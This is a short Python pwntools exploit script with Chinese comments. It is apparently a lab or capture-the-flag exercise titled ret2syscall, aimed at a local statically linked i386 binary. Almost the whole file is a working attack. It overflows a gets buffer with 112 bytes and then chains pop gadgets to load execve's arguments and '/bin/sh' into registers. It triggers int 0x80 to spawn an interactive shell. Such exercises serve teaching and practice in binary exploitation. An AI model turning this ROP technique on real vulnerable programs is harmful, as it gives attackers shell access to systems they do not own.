#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - ret2syscall
靶机: rop (静态链接, i386, NX enabled, No PIE, No Canary, Partial RELRO)

思路: 二进制里没有 system 调用序列, 也没有可执行的 .bss, 但静态链接带来了大量 gadget。
      通过 pop 序列把 execve 的三个参数装进寄存器, 再用 int 0x80 触发系统调用:
          eax = 0xb          (execve 的系统调用号, i386 上为 11)
          ebx = &"/bin/sh"   (filename)
          ecx = 0            (argv  = NULL)
          edx = 0            (envp  = NULL)
"""
from pwn import *

context(arch='i386', os='linux', log_level='debug')

# ---------- 关键地址 (全部来自 ROPgadget / 二进制静态地址, 与 ASLR 无关) ----------
pop_eax_ret       = 0x080bb196   # pop eax ; ret
pop_edx_ecx_ebx   = 0x0806eb90   # pop edx ; pop ecx ; pop ebx ; ret
int_0x80          = 0x08049421   # int 0x80
binsh             = 0x080be408   # "/bin/sh"

# ---------- 栈布局 ----------
# [112 字节填充]
# [pop eax ; ret]            -> eax = 0xb
# [0xb]
# [pop edx ; pop ecx ; pop ebx ; ret]
# [0]        -> edx = 0 (envp)
# [0]        -> ecx = 0 (argv)
# [&binsh]   -> ebx = "/bin/sh"
# [int 0x80]
payload  = b'A' * 112                      # 0x6c + 4 = 112
payload += p32(pop_eax_ret) + p32(0xb)
payload += p32(pop_edx_ecx_ebx) + p32(0) + p32(0) + p32(binsh)
payload += p32(int_0x80)

# 注意: gets 只把 '\n' 当终止符, 0x00 可以正常写入, 所以 p32(0) 不需要特殊处理;
#       但 payload 中绝不能出现换行符, 否则 gets 会提前截断。
assert b'\n' not in payload, "payload 含换行符, gets 会截断"

print("[*] payload len =", len(payload))
hexdump(payload)

p = process('./rop')
p.sendline(payload)
p.interactive()
